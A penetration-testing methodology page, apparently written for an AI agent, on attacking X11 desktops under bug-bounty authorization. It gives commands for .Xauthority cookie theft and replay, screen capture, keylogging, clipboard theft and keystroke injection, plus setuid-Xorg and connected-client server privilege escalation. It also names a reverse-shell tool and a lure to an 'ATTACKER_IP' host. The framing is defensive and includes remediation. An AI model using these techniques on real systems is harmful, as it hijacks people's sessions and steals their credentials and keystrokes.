---
technology: "X Window System (X11)"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: desktop
status: thin
evidence: "2 writeups (see ../internal coverage ledger) — thin unit, upstream-weighted by design"
provenance: "corpus-mined from 2 writeups in the writeup corpus + upstream-verified: X.Org advisory 2018-10-25 (CVE-2018-14665: xorg-server 1.19.0–1.20.2, -modulepath/-logfile, fixed 1.20.3, setuid precondition), xauth(1)/xwd(1)/xdpyinfo(1) man pages, XDMCP spec behavior. Pass 2 wave C, 2026-11-12. Phase 6 additions: rewritten from HackTricks (hacktricks/src/network-services-pentesting/6000-pentesting-x11.md), CC BY-NC 4.0, accessed 2026-11-13 — x11-access NSE, open_x11/x11_keyboard_exec modules, xrdp.py/xwatchwin/xpra viewing, XSendEvent caveat, NFS AUTH_SYS nuance verified against nmap/metasploit repos, the archived Infosec Institute walkthrough, and the xpra README. Pass 3 enrichment, 2026-12-03: expanded to the methodology standard against upstream primary sources — X.Org security advisories index (x.org/Development/Security), the oss-security X.Org advisory of 2026-10-07 (xorg-server 21.1.25 / Xwayland 24.1.14; CVE-2026-88812 plus CVE-2026-93515–93524 and CVE-2026-93536; authenticated-X-client precondition; 9 of 12 lead to arbitrary code execution), the February 2025 advisory (CVE-2025-26594–26601, fixed 21.1.16 / 24.1.6) and the intervening 2025–2026 server advisories, the X.Org VendorRelease version-numbering doc (xdpyinfo version decode), and the Fedora/Hans de Goede rootless-Xorg references for the server-privilege model. Current-year connected-client server memory-corruption path added as Phase 4B; CVE-2018-14665 retained as the legacy variant."
last-refresh: 2026-12-03
---

Companion page: [[x11|X11 overview]] — the display/cookie trust model and where X sessions live. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# X11 Bug Bounty Methodology

Goal: from any foothold (or pure recon), determine whether a live X session exists, steal or abuse its authentication, and convert that into screen content, keystrokes, and privilege — plus the setuid-Xorg escalation path on legacy hosts and the current-year connected-client server-memory-corruption path on modern ones. X11 attacks are almost entirely post-foothold or same-subnet; they begin the moment you can execute commands on the host or reach its display ports.

**Audience and discipline.** Everything here assumes written authorization and the program's rules of engagement. X11 is unusually destructive to touch carelessly: the X server owns the victim's entire interactive session, so an injected keystroke lands in whatever they are doing and a crash takes their whole desktop down. Every technique below is single-request / single-action and evidence-oriented. The state-changing steps (keystroke injection, exploit PoCs that can crash the server) are explicitly gated and are the last thing you do, never the first.

## Where the money is (triage priority)

Work these in order on a fresh target. The first three are the bread and butter; items 4–5 are the escalation that turns "I can see the screen" into "I can run code."

| Priority | Class | Precondition | Typical impact |
|---|---|---|---|
| 1 | Session hijack via cookie theft (`.Xauthority` replay) | read access to a live display owner's home / NFS export / backup | Critical — full control of an interactive (often admin) session |
| 2 | No-auth network display (`xhost +` / open 6000-6063) | the server accepts clients with no cookie at all | Critical — same as #1 with no cookie needed |
| 3 | Screen/keystroke/clipboard harvest through a connected session | you are an accepted X client (via #1 or #2) | High–Critical — screenshots of root terminals, typed passwords, copied secrets |
| 4 | Connected-client X **server** memory corruption (current-year CVEs) | you are an authenticated X client + server is below the fix version | Critical — code execution in the server process (root on legacy/root-run Xorg; session user on rootless/Xwayland) |
| 5 | Setuid-Xorg argument privesc (CVE-2018-14665, legacy) | `Xorg`/`Xorg.wrap` setuid root + console access | Critical — direct root, but version-gated to 1.19.0–1.20.2 |
| 6 | XDMCP exposure (UDP/177) | display manager answers queries | Medium–High — remote desktop-login oracle, segment enumeration |
| 7 | Client-side library parsing bugs (libX11/libXpm/libXfont2/…) | you can feed a victim's X client attacker data (malicious server replies, XPM, fonts) | High — code execution in the victim's client process |

Phases 1–3 build and exploit the session; Phase 4/4B are the two code-execution escalations; Phases 5–6 round out reach. The distinguishing X11 fact underneath all of it: **the cookie is the credential, and once you hold it the server trusts you completely** — screen capture, keylogging, injection, and (on a vulnerable version) server-side code execution are all just things a trusted client is allowed to do.

## Rules of engagement — what NOT to do at volume

- **Never fire a server memory-corruption PoC at a live session on a bounty.** These bugs (Phase 4B) crash the X server when they miss, which drops the victim's entire desktop — a visible, disruptive DoS. Prove the *chain* (connected access + version in range + server UID) and stop; detonate only on a disposable session you own, under explicit authorization.
- **Capture one frame, not a recording.** A single `xwd` screenshot is the evidence; continuous screen recording or long-running keyloggers are intrusive persistence, not proof.
- **Keystroke injection is a last resort.** Typing into the victim's real terminal is a state change; demonstrate it against a window you control (e.g. your own `xterm` on their display) rather than their root shell, unless the program explicitly wants impact shown.
- **Do not broadcast-sweep XDMCP across a whole segment** unless scoped — a broadcast query lights up and enumerates every willing host and is noisy by design. Prefer a directed query to the in-scope host.
- **Clean up.** Delete any `.Xauthority` copies you dropped (`/tmp/.Xauthority` etc.), remove merged keys from your own `xauth` store, and close viewers/listeners. Note the cookie's mtime for your report instead of leaving tooling attached.

## Phase 1 — Enumerate displays (recon)

Precondition: a shell on the host, or network reach to its display ports. Goal: a list of live displays, which user owns each, where the cookie files are, and (if network-reachable) whether the server even needs a cookie.

On-host (any shell):

```
w                                  # FROM column: who is on :0 / display numbers
ps aux | grep -iE 'Xorg|X11'       # server processes, -auth arguments, display numbers
ls -la /tmp/.X11-unix/             # one socket per live display (X0, X1, ...)
ls -la /home/*/.Xauthority         # cookie files in every home (note owners + modes)
echo $DISPLAY $XAUTHORITY          # your current context (often empty on shells)
```

Expected output, read like this:

```
# w  -> a FROM of ":0" (not a hostname/IP) means a local GUI session on display :0
USER     TTY      FROM     LOGIN@   IDLE   WHAT
alice    tty2     :0       09:14    0.00s  /usr/lib/.../gnome-session
# /tmp/.X11-unix/ -> each X<n> socket is a live display number n
srwxrwxrwx 1 root root 0 ... X0        # display :0 is up
# ps -> the -auth path is the server's own cookie file; note which UID runs Xorg
```

Record which UID owns the `Xorg`/`Xwayland` process (`ps -o user= -C Xorg`, `ps -o user= -C Xwayland`) — that is the privilege a Phase 4B server bug would execute with, and it is the single most important fact for scoring any server-side escalation.

Off-host (network):

```
nmap -sU -p 177 <target>           # XDMCP (display manager query)
nmap -p 6000-6063 <target>         # network X servers (display N = port 6000+N)
xdpyinfo -display 198.51.100.10:0  # answers without auth on xhost+ hosts — free recon
```

`xdpyinfo` doing anything other than erroring out is itself the finding for a network target: it means the server took your connection without a cookie. On success it prints the server identity and version you need for Phase 4B:

```
name of display:    198.51.100.10:0
vendor string:    The X.Org Foundation
X.Org version: 21.1.14            # <- the exact version string; compare to the CVE table
```

(`xdpyinfo` derives that line from the server's `VendorRelease`; for X.Org servers the integer encodes `major*10000000 + minor*100000 + patch*1000` and the tool prints it as `X.Org version: M.m.P`. Xwayland reports the same vendor string but a `24.1.x` version — the version number tells you which server you are talking to.)

Decision: live local display (`/tmp/.X11-unix/X0` + a user in `w`'s FROM on `:0`) → Phase 2. Network-exposed 6000/tcp that `xdpyinfo` answers → you already have access; skip cookie theft, go to Phase 3 (and check the version for Phase 4B). UDP/177 open → Phase 5.

**Evidence to capture:** the `w`/`ps`/`ls` lines proving a live display and its owner; the `xdpyinfo` banner (display, vendor, version) for any server you could reach; the owning UID of the server process.

## Phase 2 — Steal the session cookie

Precondition: a read primitive that reaches the display owner's home directory (local shell, LFI/file-read, mounted export, or a recovered backup). Goal: a copy of the `MIT-MAGIC-COOKIE-1` that authenticates the live display.

Any of these gets you the credential file:

- **Read primitives**: LFI/file-read for `/home/<user>/.Xauthority` (and root's — the display owner's file, not root's, is what authenticates; root's matters if root owns the console session).
- **NFS-exported homes**: mount the export, read the file directly (`cat /mnt/export/.Xauthority | base64`), decode on your side (`echo <b64> | base64 -d > /tmp/.Xauthority`). Real usage moved the cookie exactly this way from an exported home directory.
- **Backups / dotfile archives / dropped copies** (`.Xauthority.bak`, home tars).
- **Wrong-permission files**: `.Xauthority` should be 0600; group/world-readable instances are themselves a finding.

Inspect what you got before replaying it — the cookie file is binary, and `xauth list` tells you which display and hostname it actually authenticates:

```
xauth -f /tmp/.Xauthority list
# example.com/unix:0  MIT-MAGIC-COOKIE-1  a1b2c3...   <- display :0, local socket
# example.com:0       MIT-MAGIC-COOKIE-1  a1b2c3...   <- same key, TCP form
```

A file that lists `:1` while `w` shows the admin on `:0` will not authenticate the session you want — match the display numbers before you burn a connection attempt.

Merge or point:

```
export XAUTHORITY=/tmp/.Xauthority   # point at your copy
export DISPLAY=:0                    # the display you identified in Phase 1
xdpyinfo                             # CONNECTION TEST: no error = you are the session
# alternative: merge into your own authority
xauth add <host>:0 . <hexkey>        # key from: xauth -f /tmp/.Xauthority list
```

If `xdpyinfo` fails with `Invalid MIT-MAGIC-COOKIE-1`, the cookie is stale (session restarted) — re-steal; if it fails with connection refused, wrong display number — re-run `w`. Over the network, the cookie's hostname component must match and 6000+n must be reachable; a cookie that works on the Unix socket but not over TCP means the server was started with `-nolisten tcp` (the modern default) — pivot to the local socket via your foothold rather than from your own host.

**Evidence to capture:** the stolen file's path, owner, mode, and mtime (mode `0640`/world-readable, or an mtime proving it was live, is itself part of the finding); the `xauth list` line showing the display it authenticates; a successful `xdpyinfo` banner proving replay worked. Do **not** exfiltrate the raw cookie into a report — it is a live credential; record its fingerprint, not its value.

## Phase 3 — Harvest through the session

Precondition: a successful connection (Phase 2 replay, or open/no-auth access from Phase 1/6). You are now a trusted X client. Impact in descending value:

```
# Screen capture (what is on their screen right now — root terminals included)
xwd -root -screen -silent -display :0 > /tmp/screen.xwd
convert /tmp/screen.xwd /tmp/screen.png        # ImageMagick; exfil the png
# window-by-window: xwininfo -root -tree first, then xwd -id <windowid>

# Keystroke capture (typed passwords land in your log)
xspy -display :0                               # classic X keylogger, dumps to stdout
xinput test-xi2 --display :0                   # event stream incl. RawKeyRelease (XI2)
# record/inject via XRecord/XTest-based tooling (xdotool for injection)

# Clipboard (recently copied credentials)
xclip -o -selection clipboard                  # also -selection primary
xsel -ob / xsel -op

# Input injection (type as the user — into their terminal if you dare)
xdotool type --window <windowid> "command"
xdotool key Return
```

Report framing: screen capture of an administrator session is usually full compromise — the capture includes their open root terminal, browser sessions, and any on-screen secrets. Capture FIRST (evidence), keylog second (persistence), inject last (most intrusive).

**Evidence-first ordering, stated as a procedure:**
1. One `xwd` root screenshot → convert to PNG. This single frame is the whole finding for a hijacked admin session; redact secrets before attaching.
2. `xwininfo -root -tree` to name the interesting windows (an admin `xterm`, a browser) — the window-ID list is tidy evidence that you could target specific windows without dumping more pixels.
3. Clipboard read is a single call; note *that* credentials were present, don't hoard them.
4. Keylogging and injection only if the program wants demonstrated impact. For injection, prove it against a benign window you spawn on their display (`xterm -display :0 -e 'echo PoC'`) rather than their real root shell, unless explicitly authorized to show the worst case.

**Evidence to capture:** the PNG (redacted), the window-tree listing, and a one-line note of which high-value apps were open. Keep volume to a single pass.

## Phase 4 — Privilege escalation via privileged Xorg (CVE-2018-14665)

Preconditions: Xorg setuid root (or `Xorg.wrap` setuid) AND unprivileged console access (physical or serial-console-equivalent, or an exploit path that can start X).

```
ls -l /usr/bin/Xorg /usr/lib/xorg/Xorg.wrap            # look for the setuid bit
Xorg -version                                           # gate: 1.19.0 <= v < 1.20.3
```

Two escalation forms (upstream advisory, October 2018):

- **`-modulepath`**: start the server with a module path you control; a loaded module executes inside the privileged server process.
- **`-logfile`**: overwrite an arbitrary file with log content you partially control (font-path strings via `-fp` are logged); the classic target is `/etc/shadow` with an injected, hash-bearing line, then `su` with the matching password.

Public exploit code exists for both; the version gate is hard (fixed in 1.20.3). If the bit is absent, stop — the CVE does not apply. Modern distributions dropped the setuid bit in favour of logind-managed rootless servers, so on a current host this phase usually fails fast at the `ls -l` check — which is exactly when you pivot to Phase 4B instead.

**Evidence to capture:** the `ls -l` line showing the setuid bit, the `Xorg -version` line inside the gate, and the controlled result of the chosen vector (a planted account or a benign file write) — not a live `/etc/shadow` edit on a production host.

## Phase 4B — Connected-client X server memory corruption (current-year path)

This is the modern replacement for Phase 4, and it does **not** need a setuid bit or console access. Every X.Org server memory-corruption advisory from 2024 through 2026 carries one precondition, stated in the advisories themselves: *"an authenticated X client."* Phase 2 cookie theft (or Phase 1/6 open access) is precisely that. So once you are a connected client, a server that is below the fix version is a code-execution primitive inside the server process.

Preconditions: you are an accepted X client on the display (Phase 2/3), AND the server version is below the relevant fix (see the CVE table). Steps:

```
# 1. Fingerprint the server: version AND which server it is
xdpyinfo | grep -iE 'vendor string|X.Org version'
#   vendor string: The X.Org Foundation
#   X.Org version: 21.1.14        <- Xorg 21.1.x  (or 24.1.x => Xwayland)

# 2. Determine the privilege the bug would execute with
ps -o user= -C Xorg               # root  => server-side code exec is a ROOT LPE
ps -o user= -C Xwayland           # the session user => code exec as that user
```

Map the version to the advisory range (table below). The impact is entirely a function of how the server runs — establish this before you claim anything:

- **Legacy / root-run Xorg** (server process owned by `root`, as on many non-logind setups, display managers that start Xorg as root, and older distros): code execution in the server is **code execution as root** — a clean local privilege escalation that needs only a connected client, no setuid binary, no console.
- **Rootless Xorg** (Xorg ≥ 1.16 built with systemd-logind support, started as the logged-in user): the server runs as that user, so code execution consolidates control of their session rather than crossing to root — lateral, not vertical, but still arbitrary code execution in a new context.
- **Xwayland** (version `24.1.x`): runs as the session user under the compositor; same user-level impact as rootless Xorg.

The October 2026 advisory alone fixed 12 bugs reachable by an authenticated client (XKB `SetGeometry`/`ResizeKeyType`/`ChangeKeycodeRange`, Present cross-window notify, XInput passive-grab, GLX `RenderLarge`, XFixes pointer-barrier, RandR `ChangeProviderProperty`, Glamor `CopyArea`), nine of which the advisory states can lead to arbitrary code execution (the rest are DoS / information disclosure). The February 2025 batch (XKB use-after-free + heap/OOB overflows) and the 2025–2026 server advisories are the same class and the same precondition.

**Discipline (this is the DoS trap).** These are memory-corruption bugs: a missed exploit crashes the X server, which kills the victim's whole desktop — loud and disruptive. On a bounty, do not detonate against the live session. The reportable artifact is the *chain*, assembled from non-destructive observations:

1. Proof you are a connected client (the Phase 2/3 `xdpyinfo` banner / screenshot).
2. The `X.Org version:` string, shown to be below the fix in the CVE table.
3. The `ps -o user=` line showing the server's UID (root ⇒ root LPE).

That triplet is a credible, defensible report without ever crashing anything. If — and only if — the program authorizes exploitation, do it against a disposable session you control, capture the server UID before and the controlled code-exec/crash after, and never against the target's real logged-in user.

**Client-side mirror (reverse direction).** The same advisory cycles patch the *client* libraries — libX11, libXpm, libXrender, libXfont2, libXi, libXtst (e.g. the October 2026 client-library advisory). Those matter when you can make a victim's X client parse attacker-controlled data: a malicious XPM image or BDF/PCF font on a font path you influence, or crafted server replies when you lure an admin to `ssh -X ATTACKER_IP` into a hostile X server you run. The bug then executes in *their* client process — the classic "poison the forwarded display" chain. One-line awareness; the server path above is the primary technique.

**Evidence to capture:** the version string, the server-UID line, and your connected-client proof — the three together. For a client-side finding, the specific library version and the delivery vector (font path, malicious server, crafted image).

## Phase 5 — XDMCP (UDP/177)

Precondition: UDP/177 reachable on a display manager that answers queries.

```
# ask the display manager for a session (nets its own display on your side)
X -query 198.51.100.10 :1           # full login screen of the remote host, locally
Xnest -query 198.51.100.10 :1       # nested variant
# discovery: broadcast query answers enumerate every willing host on the segment
```

Expected result: a directed `-query` that succeeds paints the target's actual greeter (gdm/sddm/xdm login) in your local `:1` — you are now looking at the remote host's login screen rendered on your machine. A refused or silent query means XDMCP is disabled or source-restricted (the modern default).

- A manager answering queries hands you a **login interface to the target** — attack credentials there (the login path bypasses nothing, but sessions you start are yours; some appliances had no further auth).
- Report unauthenticated XDMCP on any boundary-facing host: it is a desktop-login oracle and reconnaissance feed at minimum.

**Scope note:** prefer the directed `-query <host>` form over broadcast. A broadcast query enumerates every willing host on the segment at once — useful intelligence, but noisy and often out of scope; use it only when the segment sweep is authorized.

**Evidence to capture:** a screenshot of the remote greeter rendered locally (proves the oracle), the `nmap -sU -p 177` line showing the port open, and — if a session actually starts without further auth — a redacted shot of the post-login desktop.

## Phase 6 — Remote-access tooling and follow-ups (upstream additions, 2026-11-13)

Unauthenticated-access check before any cookie work: nmap's `x11-access` NSE script
(`nmap -sV --script x11-access -p 6000 <target>`) and metasploit's
`auxiliary/scanner/x11/open_x11` both answer the one question that gates Phases 2-3 —
can a client connect with no cookie at all (the `xhost +` state)? A yes routes straight
to Phase 3 tooling with `DISPLAY=<target>:0`.

Viewing and driving the display from your host (cookie or open access in hand):

- **Live view of a single window**: `xwininfo -root -tree -display <target>:0` gives the
  window IDs; xwatchwin attaches live to one ID — the classic pair for watching a
  specific application (an admin terminal) rather than grabbing frames.
- **Whole-desktop live view / R-shell**: the xrdp.py proof-of-concept from the archived
  Infosec Institute walkthrough renders the remote `:0` interactively; run with
  `--no-disp` its **R-Shell** menu option turns the same access into a reverse shell
  connecting back to a Netcat listener (5555 in the original).
- **Maintained alternative**: xpra shadows an existing desktop session (`xpra shadow
  ssh://user@host/`) — a current, supported way to get the xwatchwin effect.
- **Keystroke injection caveat**: `xdotool type --window <id>` delivers events via
  XSendEvent and many applications silently ignore them; `windowactivate --sync` on the
  target window followed by plain `type`/`key` is the reliable order. Metasploit's
  `exploit/unix/x11/x11_keyboard_exec` automates the keyboard-injection-to-execution
  step against an accessible display.

Post-connection enumeration (beyond Phase 3): xlsclients lists every other client
attached to the display (who is doing what), `xprop -root _NET_ACTIVE_WINDOW` names the
currently focused window, and `xinput --list` inventories input devices.

Two reachability notes worth carrying into reports:

- **NFS AUTH_SYS and the cookie**: on an NFS-exported home the server enforces only the
  numeric UID/GID the client asserts; `root_squash` remaps UID 0 but protects no other
  UID, so any client permitted on the export can present the victim's UID and read
  `.Xauthority` regardless of its on-host permissions. A readable cookie is a lead, not
  access — it must match a live, reachable display.
- **Internet-facing X**: Shodan `port:6000 x11` surfaces network-reachable displays;
  every hit is an x11-access check away from full GUI compromise.

## Configuration failure modes — VULNERABLE / SECURE pairs

X11's bug classes are overwhelmingly configuration-level. These are the three settings that decide whether a target is exploitable; recognise them in a target's startup scripts and sshd config, and cite the secure form in your remediation.

Access control (the `xhost +` class):

```
# VULNERABLE — authentication disabled; any client, any host, no cookie
xhost +                         # ACL fully open — network clients connect with no credential
#   commonly buried in a kiosk .xinitrc / .xsession / vendor startup script

# SECURE — cookie-only auth, no host ACL entries; if host-based is unavoidable, scope it tightly
xhost -                         # drop host ACLs; rely on MIT-MAGIC-COOKIE-1
xhost +SI:localuser:alice       # server-interpreted single local user, never a bare "+"
```

SSH X-forwarding trust (the `-Y` / trusted-forwarding class):

```
# VULNERABLE — untrusted boundary granted full trust
ssh -Y user@jumphost            # ForwardX11Trusted: remote clients get XTEST/keylog/screenshot
#   -> a compromised jumphost becomes a keylogger on YOUR local display
#   -X also decays to trusted once the SECURITY-extension timeout lapses with no ForwardX11Timeout

# SECURE — forwarding off unless needed; untrusted + bounded when it is
#   sshd_config:  X11Forwarding no        (unless a real need exists)
#   client:       ssh -X with a short ForwardX11Timeout; never -Y to an untrusted host
```

Server privilege and display-manager exposure:

```
# VULNERABLE — setuid-root server binary and/or XDMCP open to the segment
#   /usr/lib/xorg/Xorg setuid root     -> argument-parsing bugs reach root (CVE-2018-14665)
#   display-manager [xdmcp] Enable=true with no source restriction

# SECURE — rootless, logind-managed server; XDMCP disabled
#   Xorg started by systemd-logind as the session user, no setuid bit on the binary
#   XDMCP disabled (the modern gdm/sddm default); 6000-6063 not listening (-nolisten tcp)
```

## Decision points

| Situation | Action |
|---|---|
| Cookie read + `w` shows `:0` user | replay cookie, `xwd` screenshot immediately |
| `xhost +` / no-auth network X (6000/tcp) | connect directly from your host; screen/keylog without any cookie |
| Cookie stale | session restarted; re-read `.Xauthority` (mtime tells you when) |
| ssh `-X`/`-Y` forwarding present on a jump host | stolen cookies on the jump host compose with forwarding to reach interior displays |
| Connected client + `X.Org version` below the CVE-table fix | Phase 4B: fingerprint server UID (`ps -o user= -C Xorg`); root ⇒ root LPE chain, report without detonating |
| Setuid Xorg, version 1.19.0–1.20.2, console access | CVE-2018-14665 modulepath/logfile privesc |
| Server runs rootless / as the session user | server bug = code exec as that user (lateral); no setuid path — lean on Phase 4B chain, not Phase 4 |
| UDP/177 open | XDMCP query; enumerate + login oracle |

## Verified CVE quick table

Weighted to current-year advisories. Every row below the first shares the same live precondition — **you are a connected / authenticated X client** — which is exactly what Phases 1–2 give you; the version gate decides whether the client-to-server bug is present. Compare the `X.Org version:` string from `xdpyinfo` to the fix column.

| Version gate | CVE(s) | Problem | Precondition | Fixed |
|---|---|---|---|---|
| xorg-server 1.19.0–1.20.2 | CVE-2018-14665 | `-modulepath` / `-logfile` argument parsing → root (legacy; one-line context) | setuid Xorg + console access | 1.20.3 |
| xorg-server < 21.1.16 / Xwayland < 24.1.6 | CVE-2025-26594 … 26601 | XKB use-after-free + heap/OOB buffer overflows; several lead to code execution | authenticated X client | 21.1.16 / 24.1.6 |
| < 21.1.17 / 24.1.7 (49176 → 21.1.18 / 24.1.8) | CVE-2025-49175 … 49178 | Render-extension OOB access, Big-Requests integer overflow | authenticated X client | 21.1.17 / 24.1.7 |
| < 21.1.19 / 24.1.9 | CVE-2025-62229 / 62230 / 62231 | Present-extension UAF, `XkbSetCompatMap` unsigned-short overflow | authenticated X client | 21.1.19 / 24.1.9 |
| < 21.1.22 / 24.1.10 | CVE-2026-33999 … 34003 | connected-client memory-corruption batch | authenticated X client | 21.1.22 / 24.1.10 |
| < 21.1.23 / 24.1.12 | CVE-2026-50256 … 50263 | connected-client memory-corruption batch | authenticated X client | 21.1.23 / 24.1.12 |
| < 21.1.24 / 24.1.13 | CVE-2026-55999 / 56000 | connected-client memory-corruption batch | authenticated X client | 21.1.24 / 24.1.13 |
| < 21.1.25 / 24.1.14 | CVE-2026-88812; CVE-2026-93515 … 93524; CVE-2026-93536 | 12 bugs across XKB / Present / XInput / GLX / XFixes / RandR / Glamor; **9 lead to arbitrary code execution**, rest DoS / info-leak | authenticated X client | 21.1.25 / 24.1.14 |
| < 21.1.26 / 24.1.15 | CVE-2026-109091 … (server batch) | latest connected-client batch | authenticated X client | 21.1.26 / 24.1.15 |
| client libraries (Oct 2026): libX11 1.8.14, libXpm 3.5.20, libXfont2, libXi, libXrender, libXtst | CVE-2026-88806 / 94283–94285 (libX11), CVE-2026-94287 (libXpm), et al. | client-side parsing bugs — triggered by malicious server replies, crafted XPM images, or crafted fonts | victim's X **client** parses attacker data | per-library fixed releases |

Reading the table: any server whose `X.Org version:` is below `21.1.25` (or Xwayland below `24.1.14`) as of the October 2026 advisory is an authenticated-client code-execution candidate — and a stolen cookie already satisfies "authenticated client." The client-library row is the reverse direction (Phase 4B's client-side mirror). CVE-2018-14665 is kept only as the legacy setuid variant; on modern hosts it almost never applies.

## Coverage closeout — falsifiable claims

Frame "done" as claims you actively tried to *disprove* and could not. For each, record the method, the result, and the boundary you did not cross so the residual-risk line stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A live X display exists and you can name its owner | `w`/`/tmp/.X11-unix/`/`ps` show no local `:0` session and no reachable 6000-6063 |
| A readable `.Xauthority` (or open server) lets you connect as the session | every cookie you can read fails `xdpyinfo` replay, and no server answers without a cookie |
| A connected client can read screen / keystrokes / clipboard | you hold a working connection but a single `xwd`/clipboard read returns nothing of value (locked screen, empty session) |
| The server version is exploitable by a connected client | `xdpyinfo`'s `X.Org version:` is at/above the current fix in the CVE table |
| Server-side code execution would be root | `ps -o user= -C Xorg`/`-C Xwayland` shows a non-root session user (rootless/Xwayland) — impact is lateral, not a root LPE |
| A setuid-Xorg privesc applies | `/usr/bin/Xorg` and `Xorg.wrap` carry no setuid bit, or the version is outside 1.19.0–1.20.2 |
| XDMCP hands out a login oracle | a directed `X -query` is refused or silent (disabled / source-restricted) |
| SSH X-forwarding composes into interior display access | `X11Forwarding no` on the bastion, or no forwarded display is reachable from your foothold |

The claims you can rarely close from pure recon: the exact server UID (needs the host) and whether a version-gated server bug is actually reachable without crashing it (you prove the chain, not the detonation). Name those as observed-chain evidence plus a remediation requirement (patch the server, drop `xhost +`, disable XDMCP), not as a demonstrated crash.

## Appendix A — Tools (prose)

- **xauth** — inspect, merge, and add `.Xauthority` cookies (`list`, `add`, `-f` for alternate files).
- **w / ps / xwininfo** — display enumeration and window-tree mapping (xwininfo for per-window capture targets).
- **xwd** — the X window/framebuffer dumper (`-root` full screen, `-id` per window, `-display` target); pair with ImageMagick's `convert` for PNG output.
- **xdpyinfo** — connection/auth test oracle; also fingerprints the server, including the `X.Org version:` line that gates Phase 4B.
- **xspy** — the classic X keystroke logger for a connected display.
- **xinput** (XI2 `test-xi2`) — raw event capture including keys, no extra keylogger binary needed.
- **xdotool** — XTest-based input injection and window management (type, key, window focus); `windowactivate --sync` then `type`/`key` is the reliable injection order.
- **xclip / xsel** — clipboard read-back (primary + clipboard selections).
- **xlsclients / xprop** — post-connection enumeration: other attached clients, and the currently focused window.
- **Xnest / X -query** — XDMCP session clients for Phase 5.
- **nmap `x11-access` / metasploit `open_x11` / `x11_keyboard_exec`** — no-cookie access check and keyboard-injection-to-execution automation for an open display.

## References

- X.Org Foundation — Security Advisories index — https://www.x.org/Development/Security/
- X.Org advisory, 2026-10-07 (xorg-server 21.1.25 / Xwayland 24.1.14; CVE-2026-88812, CVE-2026-93515–93524, CVE-2026-93536; authenticated-client precondition; 9 of 12 lead to code execution) — https://www.openwall.com/lists/oss-security/2026/10/07/23
- Help Net Security summary of the October 2026 X.Org fixes — https://helpnetsecurity.com/2026/10/07/x-org-server-fixed-vulnerabilities
- X.Org advisory, February 2025 (CVE-2025-26594–26601, fixed 21.1.16 / 24.1.6); Ubuntu tracker for the headline heap overflow CVE-2025-26596 — https://ubuntu.com/security/CVE-2025-26596
- Zero Day Initiative advisory ZDI-25-141 (CVE-2025-26596, CVSS 7.8) — https://www.zerodayinitiative.com/advisories/ZDI-25-141
- X.Org advisory, January 2024 (xorg-server 21.1.11 / Xwayland 23.2.4) — https://lists.freedesktop.org/archives/xorg/2024-January/061525.html
- X.Org advisory, October 2024 (CVE-2024-9632, xorg-server 21.1.14 / Xwayland 24.1.4) — https://lists.freedesktop.org/archives/xorg/2024-October/061764.html
- X.Org / XFree86 version numbering — how xdpyinfo decodes `VendorRelease` into `X.Org version: M.m.P` — https://www.x.org/pub/X11R6.8.1/doc/Versions3.html
- Fedora Project — "Xorg without root rights" (rootless, logind-managed server runs as the session user) — https://fedoraproject.org/wiki/Changes/XorgWithoutRootRights
- Hans de Goede — Xorg without root rights: requirements (Xorg ≥ 1.16 + logind support) — https://hansdegoede.dreamwidth.org/14253.html
- Xwayland(1) manual — rootless operation under the compositor, as the session user — https://man.archlinux.org/man/Xwayland.1
- CVE-2018-14665 — X.Org advisory, October 2018 (xorg-server 1.19.0–1.20.2, `-modulepath`/`-logfile`, fixed 1.20.3) — https://www.x.org/Development/Security/
